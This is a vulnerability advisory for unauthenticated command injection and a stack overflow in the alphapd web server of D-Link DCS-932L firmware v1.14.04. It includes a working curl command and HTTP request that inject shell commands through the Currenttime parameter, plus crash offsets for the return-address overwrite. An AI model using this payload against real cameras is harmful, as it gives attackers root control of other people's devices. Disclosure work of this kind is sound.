# [CVE-TBD] D-Link DCS-932L v1.14.04 Unauthenticated OS Command Injection

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-932L
- Version or Commit: v1.14.04
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A command injection vulnerability was discovered in D-Link DCS-932L firmware v1.14.04. The alphapd web server evaluates the HTTP request parameter "Currenttime" in websKernalParameter() on every request that passes URL authorisation, before the per-URL handler runs. When the date stored in the RTC is later than the system clock - the normal condition after boot, before the clock has been synchronised - the parameter value is formatted with sprintf() into a 64-byte stack buffer using the format string "date -s %s &", and the resulting string is passed to doSystem(), which executes it with system(). Shell metacharacters in the parameter are not escaped, so an unauthenticated attacker can append arbitrary operating-system commands. The endpoint /cgi/common.cgi requires no credentials and reaches this code path. Reproduction: curl -H "Referer: http://<host>/wizard.htm" "http://<host>/cgi/common.cgi?Currenttime=2099-01-01%3Bcat%3C/etc_ro/build%3E/tmp/pwned%3B%23" reaches /bin/sh -c 'date -s 2099-01-01;cat</etc_ro/build>/tmp/pwned;# &' and creates /tmp/pwned on the device. Because alphapd runs as root, the injected command executes with administrative privileges. The same sprintf() also overflows its 64-byte stack buffer when the parameter is longer than 55 bytes, overwriting the saved return address with attacker-controlled bytes. Proposed CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H (8.1).
```

---

## Technical Disclosure

### Summary

D-Link DCS-932L firmware v1.14.04 ships `alphapd`, a GoAhead-derived web server that also
implements the device's whole management plane. `alphapd` reads an HTTP request parameter
named `Currenttime`, interpolates it into a shell command with `sprintf()`, and executes the
result with `system()`. The parameter is attacker-controlled and is not sanitised, which
yields unauthenticated operating-system command injection. The same statement writes the
parameter into a 64-byte stack buffer without any length limit.

### Affected Product and Firmware

| Field | Value |
| --- | --- |
| Vendor | D-Link |
| Product | DCS-932L (Wireless N Day/Night Cloud Camera, hardware revision A) |
| Tested firmware | v1.14.04 (build date 2016-09-09) |
| Image file | `dcs932l_v1.14.04.bin`, 4,194,304 bytes |
| SHA-256 | `566774759031460cc71a43458418eb4152184d4318fa9b2848d291ae328f5e20` |
| CPU / ABI | MIPS32 little-endian, MIPS-II, uClibc 0.9.28 |
| Vulnerable binary | `/bin/alphapd` (536,164 bytes), ELF32 MIPS LSB, stripped but with dynamic symbols |

The image layout is a 0x50000-byte bootloader followed by an LZMA uImage. The kernel embeds
an LZMA-compressed cpio root filesystem that contains `/bin/alphapd`. `/bin/alphapd` exports
842 dynamic symbols, which makes function-level identification exact.

### Vulnerability Details and Root Cause

`websKernalParameter()` (`/bin/alphapd`, virtual address `0x00413798`) is invoked from
`websUrlProcessRequest()` for every request, immediately after `websSetEnv()` and
`websSetQuery()`:

```c
void websUrlProcessRequest(conn *wp)
{
    websSocketDeleteEvent(wp->c4);
    websSetEnv(wp);
    websSetQuery(wp);        /* attacker-controlled query/POST variables */
    websKernalParameter(wp); /* <-- vulnerable */
    ...                      /* per-URL handler dispatch */
}
```

`websKernalParameter()` starts with:

```c
if (websTestVar(wp, "Currenttime") != 0) {
    /* current time from the C library */
    time_t now; time(&now);
    struct tm *tm = localtime(&now);
    int cur_year  = tm->tm_year + 1900;
    int cur_mon   = tm->tm_mon;
    int cur_day   = tm->tm_mday;

    /* stored time from the device RTC */
    char rtc[0x20];
    getSysInfoBuffer(4, rtc, 0x20);   /* open("/dev/gpio") + ioctl */
    rtc[4] = 0; rtc[7] = 0; rtc[10] = 0;
    int rtc_year = atoi(rtc + 0);
    int rtc_mon  = atoi(rtc + 5);
    int rtc_day  = atoi(rtc + 8);

    if (cur_year < rtc_year ||
        (cur_year == rtc_year && (cur_day < rtc_mon ||
                                  (cur_day == rtc_mon && cur_mon < rtc_day)))) {
        char cmd[64];                          /* sp+0x38, 64 bytes */
        char *v = websGetVar(wp, "Currenttime", "");
        char *sp = strchr(v, ' ');
        if (sp != NULL) {
            *sp = 0;
            sprintf(cmd, "date -s %s &", v);   /* <-- unbounded write */
            doSystem(cmd);                     /* <-- system() */
            v = sp + 1;
        }
        sprintf(cmd, "date -s %s &", v);       /* <-- unbounded write */
        doSystem(cmd);                         /* <-- system() */
    }
}
```

`doSystem()` (`0x0041979c`) expands its argument as a format string into a heap buffer and
then calls `system()` on it:

```c
uint doSystem(int32_t fmt)
{
    char *buf = NULL;
    int n = vallocFmtString(&buf, 0x400, fmt, ...);
    if (n > 0x3ff) trace(1, "...");
    if (buf == NULL) return 0;
    uint r = system(buf);
    free(buf);
    return r;
}
```

The parameter value therefore reaches `/bin/sh -c` with no quoting or escaping. The
comparison that guards the block is a device-state check, not an attacker check; it is
satisfied whenever the RTC holds a later date than the kernel clock, which is exactly the
state of a camera between power-on and clock synchronisation.

Two defects live in the same statement:

1. `CWE-78` - the parameter is concatenated into a shell command and passed to `system()`
   without sanitisation.
2. `CWE-121` - the `sprintf()` destination is a 64-byte stack buffer with no bound, and
   `websSetVar()` accepts parameter values up to 512 bytes.

The decompiler's frame description confirms the destination: the function allocates
`addiu sp, sp, -0xa8`, the command buffer is `sp+0x38` and is 64 bytes, the `time_t` for
`time()` is at `sp+0x80`, and the saved return address is at `sp+0xa4`. Bytes 108..111 of
the formatted string therefore overwrite the saved return address.

### Vulnerable Component / Function / Call Chain

```
alphapd
 └─ websUrlProcessRequest          0x0041a3e8
     ├─ websSetEnv                 0x00409120
     ├─ websSetQuery               0x00409310   (stores Currenttime)
     └─ websKernalParameter        0x00413798   <-- vulnerable function
         ├─ websTestVar            0x00411f7c
         ├─ websGetVar             0x00411fbc
         ├─ getSysInfoBuffer       0x00410f58   (open "/dev/gpio" + ioctl)
         ├─ sprintf                PLT
         └─ doSystem               0x0041979c
             └─ system             PLT  -> /bin/sh -c
```

Authorisation for the request is decided before this code path. `/cgi/common.cgi` is listed
with access level `0` (open) in `/etc_ro/web/html.htm`, so a request to it is not
authenticated and still reaches `websKernalParameter()`.

### Authentication Requirements and Attack Conditions

- **Credentials: none.** `/cgi/common.cgi` has access level 0 and requires no login. The
  request only needs a `Referer` header whose host part matches the `Host` header; this is a
  cross-site-request-forgery guard, and both values are attacker-controlled, so it is
  satisfied trivially.
- **Device state:** the RTC date must be later than the kernel clock. This is the normal
  state of the device after boot: the kernel clock starts at the epoch, and the
  battery-backed RTC returns the real date, so the check succeeds and the `date -s` path is
  taken. The condition persists for as long as the clock is not synchronised (for example on
  a network without a reachable NTP server), and is re-established by every power cycle.
- **Network position:** the device web interface, typically reachable on the local network
  and reachable from the internet when the camera is port-forwarded.

### Proof of Concept and Reproduction

Normal request (baseline, no injection):

```
GET /cgi/common.cgi HTTP/1.1
Host: <host>
Referer: http://<host>/wizard.htm
```

Response: `HTTP/1.1 200 OK` with the model/version/MAC/network information block.

Malicious request:

```
GET /cgi/common.cgi?Currenttime=2099-01-01%3Bcat%3C/etc_ro/build%3E/tmp/pwned%3B%23 HTTP/1.1
Host: <host>
Referer: http://<host>/wizard.htm
```

After URL decoding the parameter is `2099-01-01;cat</etc_ro/build>/tmp/pwned;#`, and the
string handed to `/bin/sh -c` is:

```
date -s 2099-01-01;cat</etc_ro/build>/tmp/pwned;# &
```

`date` fails or sets the clock, then `cat</etc_ro/build>/tmp/pwned` writes the firmware
build identifier to `/tmp/pwned`, and `#` comments out the trailing `&`. No spaces are used
in the payload because the server splits the value at the first space.

### Observed Results and Evidence

The firmware was re-hosted with `qemu-mipsel-static` inside a network namespace, with a
file-backed replacement for `libnvram` and a shim that returns an RTC date from
`/dev/gpio`; no `alphapd` code was modified. Requests were issued from outside the namespace.

1. Baseline `GET /cgi/common.cgi` returns `200` and produces no shell execution.
2. The malicious request returns `200` and the syscall trace records:

   ```
   execve("/bin/sh", {"sh", "-c", "date -s 2099-01-01;cat</etc_ro/build>/tmp/pwned;# &"}, ...)
   ```

   and `/tmp/pwned` contains `1473428966`, the firmware build identifier.
3. The same request against a URL that requires authentication (`/cgi/image.cgi`) returns
   `401` and does not execute a command, which confirms that the vulnerable call happens
   after URL authorisation and that no credentials are needed for the level-0 endpoint.
4. With valid digest credentials the injection also fires on `/cgi/image.cgi`.
5. Sending longer values crashes the daemon and the fault address is built from the payload:
   a 104-byte value of `A` terminates the process with `SIGSEGV` and
   `si_addr=0x41414140`, and values of 120 bytes behave identically. This is the saved
   return address being overwritten by the `sprintf()` overflow.

### Security Impact

`alphapd` runs as `root` on the device. An unauthenticated attacker who can reach the web
interface can execute arbitrary operating-system commands with administrative privileges,
which allows reading the stored administrator credentials, reconfiguring the device,
installing persistent access, or using the camera as a network pivot. The memory-corruption
path additionally allows control of the saved return address and therefore potential code
execution in the context of `alphapd`.

### CWE and CVSS

- Primary weakness: `CWE-78` - Improper Neutralization of Special Elements used in an OS
  Command ('OS Command Injection')
- Secondary weakness: `CWE-121` - Stack-based Buffer Overflow (same statement)
- Proposed CVSS v3.1: `AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` (8.1)
- If the deployment exposes the camera directly to the internet, `AV:N` applies, producing
  `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` (8.6).

`AC:H` reflects the device-state precondition (RTC date ahead of the kernel clock) that the
attacker does not control directly; the attack itself needs no special conditions.

### Related CVEs / Novelty Analysis

- `CVE-2019-10999` covers a stack overflow in `alphapd` reached through the `WEPEncryption`
  parameter of `wireless.htm`. That is a different parameter, a different sink and a
  different root cause from the parameter evaluated in `websKernalParameter()`.
- The DCS-932L entries published for firmware 2.18.01 (`CVE-2024-37606`, `CVE-2025-4841`,
  `CVE-2025-4842`, `CVE-2025-4843`, `CVE-2025-5571`, `CVE-2025-5572`, `CVE-2025-5573`,
  `CVE-2026-36983`) concern other binaries and other functions (`gpio`, `ucp`, `udev`,
  `setSystemAdmin`, `setSystemEmail`, `setSystemWizard`, `sub_42EF14`) on a different
  firmware branch.
- The same GoAhead/`alphapd` code idiom has been described publicly for a camera from a
  different vendor, without an assigned CVE identifier and without a product-level record
  for any D-Link device. No CVE identifier covers this code path in any D-Link DCS-932L
  firmware, and D-Link DCS-932L does not appear in any advisory for this parameter.

### Suggested Remediation

- Do not build shell command lines from request parameters. Call the time-setting interface
  directly (`settimeofday()`/`clock_settime()`), or at minimum validate the value against a
  strict date pattern and reject any character outside `[0-9 :-]`.
- Replace the `sprintf()` into the 64-byte stack buffer with a length-checked operation, and
  bound the accepted parameter length before any formatting.
- Remove `Currenttime` handling from the generic per-request parameter path and restrict it
  to the authenticated time-configuration endpoint.
- Do not expose the camera web interface to untrusted networks; restrict management access
  to a trusted subnet.

### Disclosure Status

Privately reported. No CVE identifier has been assigned. The identifier `CVE-TBD` is a
placeholder used until a CNA assigns a number.
